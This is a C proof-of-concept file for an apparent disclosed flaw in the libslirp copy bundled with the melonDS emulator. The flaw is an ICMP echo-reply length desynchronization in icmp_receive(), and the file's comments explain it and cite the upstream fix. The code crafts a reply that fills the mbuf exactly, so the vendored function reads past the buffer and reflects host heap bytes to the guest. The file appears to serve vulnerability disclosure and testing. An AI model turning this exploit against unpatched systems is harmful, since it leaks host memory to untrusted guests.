// PoC: RIND-2026-018 (A) — ICMP echo-reply length desynchronization in the
// libslirp snapshot bundled by melonDS 1.1 (libslirp 4.8.0).
//
// Fixed upstream in commit 262c9be2 ("Fix Echo Reply Length Desynchronization
// in icmp_receive() and icmp6_receive()", release 4.9.6). The vendored copy
// in melonDS/src/net/libslirp/src/ip_icmp.c still contains the vulnerable
// icmp_receive():
//
//     struct mbuf *m = so->so_m;            // the SAVED REQUEST mbuf
//     ...
//     m->m_data += hlen; m->m_len -= hlen;
//     icp = mtod(m, struct icmp *);
//     id = icp->icmp_id;
//     len = recv(so->s, icp, M_ROOM(m), 0); // REPLY overwrites the request
//     if (so->so_type == IPPROTO_IP) {      // always true on macOS
//         ...
//         len -= inner_hlen;
//         memmove(icp, (unsigned char *)icp + inner_hlen, len);
//     }
//     ...
//     icmp_reflect(so->so_m);               // stale m_len / ip->ip_len!
//
// The reply's length is never written back into m_len / ip->ip_len (the
// upstream fix adds `m->m_len = hlen + len; ip->ip_len = m->m_len;`). When
// the reply fills the mbuf to its exact room (len == M_ROOM), the memmove
// source runs `inner_hlen` bytes past the allocation:
//
//     src_end = icp + inner_hlen + len == m_dat + m_size + inner_hlen
//
// and the out-of-bounds bytes flow into the reflected response, which is
// emitted toward the guest (host heap disclosure into guest-visible data).
//
// On macOS the branch is always active: the vendored icmp_send sets
// so->so_type = IPPROTO_IP on BSD/macOS because the ICMP socket reads back
// with the IP header included (vendored ip_icmp.c:97-108).
//
// Drive: real slirp_input() processes the guest's echo request (real
// icmp_send creates the socket + saves so->so_m); then the transport is
// stand-in (a socketpair fd swapped into so->s) carrying the crafted reply,
// and the REAL vendored icmp_receive() runs.

#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <unistd.h>

#include "libslirp.h"
#include "slirp.h"      /* struct Slirp, icmp socket list */
#include "socket.h"     /* struct socket: so->s, so->so_m */
#include "mbuf.h"       /* M_ROOM */
#include "ip_icmp.h"

static uint8_t last_frame[4096];
static size_t last_frame_len;

static ssize_t send_packet(const void *pkt, size_t pkt_len, void *opaque)
{
    if (pkt_len <= sizeof(last_frame)) {
        memcpy(last_frame, pkt, pkt_len);
        last_frame_len = pkt_len;
    }
    return (ssize_t)pkt_len;
}
static void guest_error(const char *msg, void *opaque) {}
static int64_t clock_get_ns(void *opaque) { return 0; }
static void *timer_new(SlirpTimerCb cb, void *cb_opaque, void *opaque) { return NULL; }
static void timer_mod(void *timer, int64_t expire_timer, void *opaque) {}
static void timer_free(void *timer, void *opaque) {}
static int add_poll(int fd, int events, void *opaque) { return fd; }
static int get_revents(int idx, void *opaque) { return 0; }
static void register_poll_fd(int fd, void *opaque) {}
static void unregister_poll_fd(int fd, void *opaque) {}
static void notify(void *opaque) {}

static const SlirpCb cb = {
    .send_packet = send_packet,
    .guest_error = guest_error,
    .clock_get_ns = clock_get_ns,
    .timer_new = timer_new,
    .timer_mod = timer_mod,
    .timer_free = timer_free,
    .register_poll_fd = register_poll_fd,
    .unregister_poll_fd = unregister_poll_fd,
    .notify = notify,
};

static uint16_t icmp_cksum(const void *b, size_t len)
{
    const uint8_t *p = b;
    uint32_t s = 0;
    for (size_t i = 0; i < len; i += 2)
        s += (len - i == 1) ? p[i] : ((p[i] << 8) | p[i + 1]);
    while (s >> 16) s = (s & 0xffff) + (s >> 16);
    return (~s) & 0xffff;
}

/* build the guest's ICMP echo request ethernet frame */
static size_t make_request(uint8_t *out, size_t outlen, const char *dst)
{
    uint8_t ip[20], icmp[40];
    icmp[0] = 8; icmp[1] = 0; icmp[2] = 0; icmp[3] = 0;
    icmp[4] = 0x12; icmp[5] = 0x34; icmp[6] = 0; icmp[7] = 1;
    memset(icmp + 8, 0, 32);
    uint16_t c1 = icmp_cksum(icmp, sizeof(icmp));
    icmp[2] = c1 >> 8; icmp[3] = c1 & 0xff;   /* big-endian on the wire */
    memset(ip, 0, sizeof(ip));
    ip[0] = 0x45; ip[1] = 0; ip[2] = 0; ip[3] = 20 + sizeof(icmp);
    ip[8] = 64; ip[9] = 1;
    sscanf(dst, "%hhu.%hhu.%hhu.%hhu", &ip[16], &ip[17], &ip[18], &ip[19]);
    uint16_t c2 = icmp_cksum(ip, 20);
    ip[10] = c2 >> 8; ip[11] = c2 & 0xff;
    memset(out, 0, 12);                          /* zero dst MAC: slirp treats
                                                    the frame as its own */
    out[6] = 0x52; out[7] = 0x54; out[8] = 0x00;
    out[9] = 0x12; out[10] = 0x34; out[11] = 0x99;
    out[12] = 0x08; out[13] = 0x00;              /* ethertype IPv4 */
    memcpy(out + 14, ip, 20);
    memcpy(out + 34, icmp, sizeof(icmp));
    return 14 + 20 + sizeof(icmp);
}

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    printf("== RIND-2026-018: ICMP echo-reply length desync (vendored libslirp 4.8.0) ==\n\n");

    struct in_addr net   = { .s_addr = htonl(0x0a000200) };
    struct in_addr mask  = { .s_addr = htonl(0xffffff00) };
    struct in_addr host  = { .s_addr = htonl(0x0a000202) };
    struct in_addr dhcpv = { .s_addr = htonl(0x0a00020f) };
    struct in_addr dnsv  = { .s_addr = htonl(0x0a000203) };
    struct in_addr fwd   = { .s_addr = htonl(0x0a000205) };
    struct in6_addr p6;
    inet_pton(AF_INET6, "fec0::", &p6.s6_addr);
    struct in6_addr ip6_host = p6, ip6_dns = p6;
    ip6_host.s6_addr[15] |= 2; ip6_dns.s6_addr[15] |= 3;

    Slirp *slirp = slirp_init(0, true, net, mask, host, true, p6, 64,
                              ip6_host, NULL, NULL, "fuzzing/tftp", NULL,
                              dhcpv, dnsv, ip6_dns, NULL, NULL, &cb, NULL);
    if (!slirp) { printf("slirp_init failed\n"); return 1; }

    /* 1. the guest sends an ICMP echo request through slirp */
    uint8_t frame[128];
    size_t frame_len = make_request(frame, sizeof(frame), "10.0.2.99");
    printf("[*] guest echo request frame: %zu bytes -> slirp_input\n", frame_len);
    slirp_input(slirp, frame, frame_len);

    /* 2. dump socket lists */
    printf("[DBG] icmp list: ");
    for (struct socket *s = slirp->icmp.so_next; s != (struct socket *)&slirp->icmp; s = s->so_next)
        printf("{s=%d so_m=%p} ", s->s, (void*)s->so_m);
    printf(" udp: ");
    for (struct socket *s = slirp->udb.so_next; s != (struct socket *)&slirp->udb; s = s->so_next)
        printf("{s=%d so_m=%p} ", s->s, (void*)s->so_m);
    printf("\n");

    /* 2. find the icmp socket created by icmp_send (so->so_m set) */
    struct socket *so = NULL;
    for (struct socket *s = slirp->icmp.so_next; s != (struct socket *)&slirp->icmp; s = s->so_next)
        if (s->so_m) { so = s; break; }
    if (!so) { printf("no icmp socket tracked\n"); return 1; }

    struct mbuf *m = so->so_m;
    struct ip *ip = mtod(m, struct ip *);
    int hlen = ip->ip_hl << 2;
    int room = (int)M_ROOM(m) - hlen;   /* recv room inside icmp_receive */
    printf("[*] icmp socket tracked: request m_len=%d ip_len=%d recv-room=%d\n",
           m->m_len, ip->ip_len, room);

    /* 3. swap the transport for a controlled one (stands in for the real
     *    ICMP socket that would carry the attacker's reply) */
    int sv[2];
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv) != 0) return 1;
    int old_s = so->s;
    so->s = sv[1];

    /* 4. the attacker's reply, sized to fill the room exactly */
    int total = room;
    if (total < 64) { printf("room too small\n"); return 1; }
    uint8_t reply[2048];
    memset(reply, 0x43, total);                       /* attacker bytes */
    reply[0] = 0x4a;                                  /* inner ip_hl=10 -> 40B */
    reply[1] = 0; reply[2] = 0; reply[3] = (uint8_t)(total & 0xff);
    reply[4] = (uint8_t)((total >> 8) & 0xff);
    reply[8] = 1;                                     /* proto ICMP */
    reply[9] = 10; reply[10] = 0; reply[11] = 0;      /* bogus cksum, fine */
    reply[12] = 99; reply[13] = 99; reply[14] = 99; reply[15] = 99;  /* src */
    reply[16] = 15; reply[17] = 0; reply[18] = 2; reply[19] = 10;   /* dst */
    /* rest: attacker-chosen bytes that will appear reflected */
    if (send(sv[0], reply, total, 0) != total) { printf("send failed\n"); return 1; }
    shutdown(sv[0], SHUT_WR);

    printf("[*] crafted reply: %d bytes (fills recv-room exactly), inner ip_hl=10\n", total);
    printf("[*] running the real vendored icmp_receive()...\n");
    fflush(stdout);

    icmp_receive(so);   /* <- the vulnerable function, unmodified */

    printf("icmp_receive returned (no sanitizer = silent desync; reflected frame %zu bytes)\n",
           last_frame_len);
    close(sv[0]);
    close(old_s);
    return 0;
}
